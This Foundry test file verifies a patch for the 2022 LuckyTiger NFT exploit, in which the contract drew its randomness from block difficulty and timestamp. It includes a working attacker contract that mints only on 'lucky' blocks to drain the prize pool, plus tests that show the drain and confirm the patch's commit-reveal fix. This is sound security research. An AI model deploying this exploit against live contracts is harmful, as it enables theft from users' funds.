// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the LuckyTiger (Aug 2022) predictable-randomness drain.
//
// The fix (patch/fix.diff): publicMint()/freeMint() only record a ticket (minter, block
// number, mint kind). The new revealLucky(tokenId) rolls in a LATER block from
// blockhash(mintBlock) and the token id, which no one can read while the mint executes.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-08-LuckyTiger_exp --match-path test/LuckyTiger_patch.sol -vv

interface ILuckyTiger {
    function publicMint() external payable;
    function price() external view returns (uint256);
    function withdrawAddress() external view returns (address);
    function totalSupply() external view returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
    function isPrize(uint256 tokenId) external view returns (bool);
}

interface ILuckyTigerPatched is ILuckyTiger {
    function revealLucky(uint256 tokenId) external;
}

ILuckyTiger constant NFT = ILuckyTiger(0x9c87A5726e98F2f404cdd8ac8968E9b2C80C0967);

/// The DeFiHackLabs attack from test/LuckyTiger_exp.sol, moved into its own contract so it
/// can run against both versions: refuse to play on an unlucky block, then mint ten times.
contract LuckyAttacker {
    function run() external payable {
        if (uint256(keccak256(abi.encodePacked(block.difficulty, block.timestamp))) % 2 == 0) {
            revert("Not lucky"); // only proceed on "lucky" block (same condition as victim)
        }
        bytes memory data = abi.encodeWithSignature("publicMint()");
        for (uint256 i = 0; i < 10; ++i) {
            (bool status,) = address(NFT).call{value: 0.01 ether}(data);
            require(status, "error");
        }
    }

    function onERC721Received(address, address, uint256, bytes memory) public pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    receive() external payable {}
}

contract LuckyTigerPatchTest is Test {
    uint256 constant STAKE = 0.1 ether; // 10 x 0.01 ETH
    string constant PATCHED_RUNTIME = "patch/runtime/0x9c87a5726e98f2f404cdd8ac8968e9b2c80c0967.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_403_430);
        vm.deal(address(NFT), 5 ether); // the bonus pool, as in the PoC
        vm.label(address(NFT), "luckytiger");
    }

    function _applyPatch() internal {
        vm.etch(address(NFT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same search as the PoC: warp to the first timestamp whose difficulty/timestamp parity is 1.
    function _warpToLuckyTimestamp() internal {
        uint256 baseTs = block.timestamp;
        for (uint256 i = 0; i < 4096; i++) {
            vm.warp(baseTs + i);
            if (uint256(keccak256(abi.encodePacked(block.difficulty, block.timestamp))) % 2 == 1) return;
        }
        revert("Not lucky");
    }

    function _attack() internal returns (LuckyAttacker attacker, uint256 poolBefore) {
        _warpToLuckyTimestamp();
        attacker = new LuckyAttacker{salt: bytes32(uint256(0x1ce))}();
        poolBefore = address(NFT).balance;
        vm.deal(address(this), STAKE);
        attacker.run{value: STAKE}();
    }

    /// A seed whose roll for `tokenId` is lucky (`wantLucky`) or unlucky under the patched rule.
    function _seed(uint256 tokenId, bool wantLucky) internal pure returns (bytes32 seed) {
        for (uint256 i = 1; ; i++) {
            seed = keccak256(abi.encode("seed", i));
            if ((uint256(keccak256(abi.encodePacked(seed, tokenId))) % 2 == 1) == wantLucky) return seed;
        }
    }

    /// Control: the unpatched contract refunds 1.9x on every mint of the chosen block.
    function test_vulnerable_luckyMintsDrainPool() public {
        (LuckyAttacker attacker, uint256 poolBefore) = _attack();
        uint256 poolAfter = address(NFT).balance;
        emit log_named_decimal_uint("vulnerable: attacker ETH after 10 mints (paid 0.1)", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: pool lost", poolBefore - poolAfter, 18);
        assertEq(NFT.balanceOf(address(attacker)), 10, "10 NFTs minted");
        assertEq(address(attacker).balance, STAKE + 0.09 ether, "attacker nets +0.009 ETH per mint");
        assertEq(poolBefore - poolAfter, 0.1 ether, "pool pays 0.019 + 0.001 per mint for 0.01 in");
    }

    /// The patched contract: the same attack gets no payout, and the attacker cannot learn the
    /// outcome in the block it paid in.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (LuckyAttacker attacker, uint256 poolBefore) = _attack();
        uint256 poolAfter = address(NFT).balance;
        emit log_named_decimal_uint("patched: attacker ETH after 10 mints (paid 0.1)", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: pool change (+)", poolAfter - poolBefore, 18);
        assertEq(NFT.balanceOf(address(attacker)), 10, "the mints themselves still work");
        assertEq(address(attacker).balance, 0, "no refund in the mint transaction");
        assertEq(poolAfter, poolBefore + STAKE, "pool keeps every stake");

        // The roll cannot be resolved in the block the attacker chose and paid in.
        uint256 lastId = NFT.totalSupply();
        vm.expectRevert(bytes("Reveal from the next block"));
        ILuckyTigerPatched(address(NFT)).revealLucky(lastId);
    }

    /// The lottery still works: a ticket is resolved from the mint block's hash in a later block;
    /// a win pays the minter 1.9x and the tax, a loss pays nothing, each ticket resolves once.
    function test_patched_revealPaysWinnerFromLaterBlock() public {
        _applyPatch();
        ILuckyTigerPatched nft = ILuckyTigerPatched(address(NFT));
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 0.01 ether);
        vm.deal(bob, 0.01 ether);
        uint256 mintBlock = block.number;
        address tax = nft.withdrawAddress();

        vm.prank(alice);
        nft.publicMint{value: 0.01 ether}();
        uint256 aliceId = nft.totalSupply();
        vm.prank(bob);
        nft.publicMint{value: 0.01 ether}();
        uint256 bobId = nft.totalSupply();
        assertEq(nft.ownerOf(aliceId), alice);
        assertEq(nft.ownerOf(bobId), bob);

        // Next block: the mint block's hash is now known (set it so alice wins, bob loses).
        vm.roll(mintBlock + 1);
        bytes32 seed = _seed(aliceId, true);
        if (uint256(keccak256(abi.encodePacked(seed, bobId))) % 2 == 1) {
            for (uint256 i = 2; ; i++) {
                seed = keccak256(abi.encode("seed", i));
                if (
                    uint256(keccak256(abi.encodePacked(seed, aliceId))) % 2 == 1
                        && uint256(keccak256(abi.encodePacked(seed, bobId))) % 2 == 0
                ) break;
            }
        }
        vm.setBlockhash(mintBlock, seed);

        uint256 taxBefore = tax.balance;
        nft.revealLucky(aliceId); // anyone may reveal; the prize goes to the minter
        assertEq(alice.balance, 0.019 ether, "winner gets price * 190 / 100");
        assertEq(tax.balance - taxBefore, 0.001 ether, "withdrawAddress gets price * 10 / 100");
        assertTrue(nft.isPrize(aliceId), "winning token is marked as a prize");

        nft.revealLucky(bobId);
        assertEq(bob.balance, 0, "loser gets nothing");
        assertFalse(nft.isPrize(bobId));

        vm.expectRevert(bytes("No pending ticket"));
        nft.revealLucky(aliceId); // each ticket resolves once
    }

    /// A ticket revealed after the 256-block blockhash window cannot win (blockhash is 0).
    function test_patched_expiredTicketCannotWin() public {
        _applyPatch();
        ILuckyTigerPatched nft = ILuckyTigerPatched(address(NFT));
        address carol = makeAddr("carol");
        vm.deal(carol, 0.01 ether);
        vm.prank(carol);
        nft.publicMint{value: 0.01 ether}();
        uint256 id = nft.totalSupply();
        uint256 mintBlock = block.number;
        vm.roll(mintBlock + 300);
        assertEq(blockhash(mintBlock), bytes32(0), "mint block is outside the blockhash window");
        nft.revealLucky(id);
        assertEq(carol.balance, 0, "expired ticket pays nothing");
        assertFalse(nft.isPrize(id));
    }
}
